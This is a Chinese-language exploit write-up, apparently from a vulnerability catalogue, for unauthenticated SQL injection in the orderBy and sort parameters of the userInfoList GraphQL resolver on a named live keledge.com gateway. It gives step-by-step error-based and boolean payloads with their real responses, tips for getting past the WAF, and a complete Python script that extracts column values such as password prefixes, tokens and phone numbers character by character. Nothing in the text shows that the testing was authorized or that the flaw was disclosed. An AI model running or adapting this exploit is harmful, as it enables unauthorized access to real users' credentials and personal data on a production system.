# DCD GraphQL userInfoList(orderBy / sort) ORDER BY 报错 + 布尔盲注

## 结论
`https://dcdgateway.keledge.com/transfer/dcd/php/graphql` 的 `userInfoList` 解析器存在两处裸拼注入：

- `orderBy`：服务端按逗号 `explode`，每个片段若含反引号则原样拼接（不做转义）；
- `sort`：完全原样拼接，不被反引号包裹，且支持逗号分段。

最终 SQL 形态：

```sql
SELECT * FROM `UserInfo` WHERE (`IsDeleted` = 0) AND (`AqrId` = '<aqrId>')
ORDER BY {orderBy} {sort} DESC LIMIT {ps}
```

用 `CASE WHEN (<cond>) THEN `Id` ELSE EXP(710) END` 控制求值：条件假 → MySQL 抛 `1690 DOUBLE value is out of range in 'exp(710)'`，500 响应把**完整 SQL 语句 + MySQL 错误码**原样回显；条件真 → 200 正常返回。由此得到「报错回显 + 布尔差分」双原语，可对当前行任意列做逐位提取。

> 与已有条目 `keledge-dcd-graphql-contentlist-orderby-boolean-blind-sqli`（id 580）的区别：那是 `contentList`/Content 表、靠首行 Id 方向做无回显布尔；本条是 `userInfoList`/UserInfo 表、新增独立的 `sort` 注入点、且是**报错回显型**（无需 ps=1、无需 `#` 注释）。两条互补，别当重复。

## 前置条件
1. 无需任何账号 / 登录态 / 有效 token：`token` 传任意值（如 `x`）即通过签名校验。
2. `Content-Type: application/x-www-form-urlencoded`。
3. 每个请求换新 `Nonce`（随机 uuid；复用旧 Nonce 返回 `Code 13` 防重放）与新的 `timestamp`。
4. 需要一个 `aqrId`（机构 ID）。基线用 `770826922346156032`（gdrm 机构，命中 1 行；该值可换，只要该机构下有用户）。
5. 目标 `UserInfo` 表在 `AqrId=<aqrId>` 下必须至少命中 1 行，否则 ORDER BY 表达式不求值、不报错（见判据 ⑤）。

## 公共参数
```
BridgePlatformName=aqrcloud_web&appid=142&apiversion=1.0&platform=web
&Nonce=<随机uuid>&timestamp=<unix秒>&token=x&aqrId=<机构ID>
```
query 走表单字段 `query=...`（`operationName` 可空）。

## 请求与判据（逐条对应实测回显）

### ① 基线：确认机构下命中行
```
POST /transfer/dcd/php/graphql
Content-Type: application/x-www-form-urlencoded

query=query{userInfoList(orderBy:"`Id`"){TotalCount ItemList{Id UserTypeId}}}
&aqrId=770826922346156032&appid=142&token=x&Nonce=<uuid>&timestamp=<utc>
```
→ `200 {"Success":true,"Code":200,"Data":{"userInfoList":{"TotalCount":1,"ItemList":[{"Id":"770826922371321856","UserTypeId":3}]}}}`

判据：`TotalCount ≥ 1` 才有后续差分。

### ② orderBy 条件为真 → 200
```
query=query{userInfoList(orderBy:"CASE WHEN (`UserTypeId`=3) THEN `Id` ELSE EXP(710) END"){TotalCount ItemList{Id}}}
```
→ `200 {"Success":true,...,"ItemList":[{"Id":"770826922371321856"}]}`

### ③ orderBy 条件为假 → 500 + 完整 SQL 回显
```
query=query{userInfoList(orderBy:"CASE WHEN (`UserTypeId`=1) THEN `Id` ELSE EXP(710) END"){TotalCount ItemList{Id}}}
```
→
```
500 {"Success":false,"Code":0,"Description":"SQLSTATE[22003]: Numeric value out of range: 1690 DOUBLE value is out of range in 'exp(710)'
The SQL being executed was: SELECT * FROM `UserInfo` WHERE (`IsDeleted` = 0) AND (`AqrId` = '770826922346156032') ORDER BY CASE WHEN (`UserTypeId`=1) THEN `Id` ELSE EXP(710) END DESC LIMIT 10","Data":null}
```

### ④ sort 是独立注入点（支持逗号、不被反引号包裹）
```
query=query{userInfoList(orderBy:"`Id`",sort:"DESC, (CASE WHEN (`UserTypeId`=1) THEN `Id` ELSE EXP(710) END)"){TotalCount ItemList{Id}}}
```
→
```
500 ... ORDER BY `Id` DESC, (CASE WHEN (`UserTypeId`=1) THEN `Id` ELSE EXP(710) END) LIMIT 10
```
`s — 说明 sort 被原样拼进 ORDER BY，是第二条可用通道。

### ⑤ 读当前行任意列（Password 差分）
```
query=query{userInfoList(orderBy:"CASE WHEN (LEFT(`Password`,3)='E7D') THEN `Id` ELSE EXP(710) END"){TotalCount ItemList{Id}}}
```
→ 200 = 前缀命中；500/EXP(710) = 不命中。说明表内所有列都可作为布尔条件读取。

### ⑥ 阴性对照：无命中行时假条件也不报错
```
query=query{userInfoList(orderBy:"CASE WHEN (`UserTypeId`=3) THEN `Id` ELSE EXP(710) END"){TotalCount ItemList{Id}}}
&aqrId=0
```
→ `200 {"Success":true,...,"TotalCount":0,"ItemList":[]}`

判据要点：ORDER BY 表达式只为命中行求值，`aqrId` 选错（0 或无用户机构）会得到"永真"的假象，务必先用 ① 确认命中。

## 复现脚本（python-requests）
```python
#!/usr/bin/env python3
# DCD GraphQL userInfoList(orderBy/sort) 报错+布尔注入 逐位提取
# 用法: python3 dcd_userinfo_blind.py "SELECT Password FROM UserInfo LIMIT 1"
import requests, uuid, time, sys, urllib3
urllib3.disable_warnings()
URL = "https://dcdgateway.keledge.com/transfer/dcd/php/graphql"
AQR = "770826922346156032"

def cond(expr, via="orderBy"):
    if via == "orderBy":
        payload = f'CASE WHEN ({expr}) THEN `Id` ELSE EXP(710) END'
        q = f'query{{userInfoList(orderBy:"{payload}"){{TotalCount ItemList{{Id}}}}}}'
    else:
        payload = f'DESC, (CASE WHEN ({expr}) THEN `Id` ELSE EXP(710) END)'
        q = f'query{{userInfoList(orderBy:"`Id`",sort:"{payload}"){{TotalCount ItemList{{Id}}}}}}'
    d = {"query": q, "aqrId": AQR, "appid": "142", "apiversion": "1.0",
         "BridgePlatformName": "aqrcloud_web", "platform": "web",
         "Nonce": uuid.uuid4().hex, "timestamp": str(int(time.time())), "token": "x"}
    r = requests.post(URL, data=d, timeout=20, verify=False)
    if r.status_code == 200:
        j = r.json()
        return j.get("Data", {}).get("userInfoList", {}).get("TotalCount", 0) > 0
    if r.status_code == 500 and "out of range in 'exp(710)'" in r.text:
        return False
    raise RuntimeError(f"unexpected {r.status_code}: {r.text[:200]}")

def extract(expr, maxlen=128):
    out = ""
    for i in range(1, maxlen + 1):
        lo, hi = 0, 255
        while lo < hi:
            mid = (lo + hi + 1) // 2
            if cond(f"ASCII(SUBSTRING(({expr}),{i},1))>{mid-1}"):
                lo = mid
            else:
                hi = mid - 1
        if lo == 0: break
        out += chr(lo); sys.stdout.write(chr(lo)); sys.stdout.flush()
    print(); return out

if __name__ == "__main__":
    print(extract(sys.argv[1] if len(sys.argv) > 1 else "SELECT DATABASE()"))
```

## 限制（为什么不能直接拖全库）
- 服务端强制 `WHERE AqrId = '<aqrId>'` 且 `IsDeleted=0`，只能观察**该机构内当前行/当前行集合**；
- WAF 对 `FROM`（大小写/注释/内联变体）整体拦截，`information_schema` 类跨表读取走不通；
- 无堆叠、分号不作分隔；`INTO OUTFILE` 在 ORDER BY 上下文不可用。
- 因此本条定位为：**读取当前命中行全部列值 + 回显完整 SQL/MySQL 指纹**（如 Password 前缀、Token、手机号等），而非全库提取。

## 常见失败原因
1. `Nonce` 复用 → `Code 13` 防重放，换新 Nonce 重发。
2. 选错 `aqrId` 或机构无用户 → `TotalCount=0`，ORDER BY 不求值，条件假也变 200，误判为"永真"。
3. `orderBy` 值里的反引号/逗号/引号未做表单编码 → 请求体解析错位，返回 Code 13/参数错误。
4. `sort` 用逗号开头时漏掉前置片段（如 `sort="DESC, (...)"`），拼接后 `ORDER BY `Id` DESC, (...)` 才成立。
5. WAF 对 `FROM`/`SELECT` 子查询敏感：不要在 ORDER BY 里直接写子查询取其他表，改用当前行列 + `LEFT/RIGHT/ASCII/SUBSTRING`。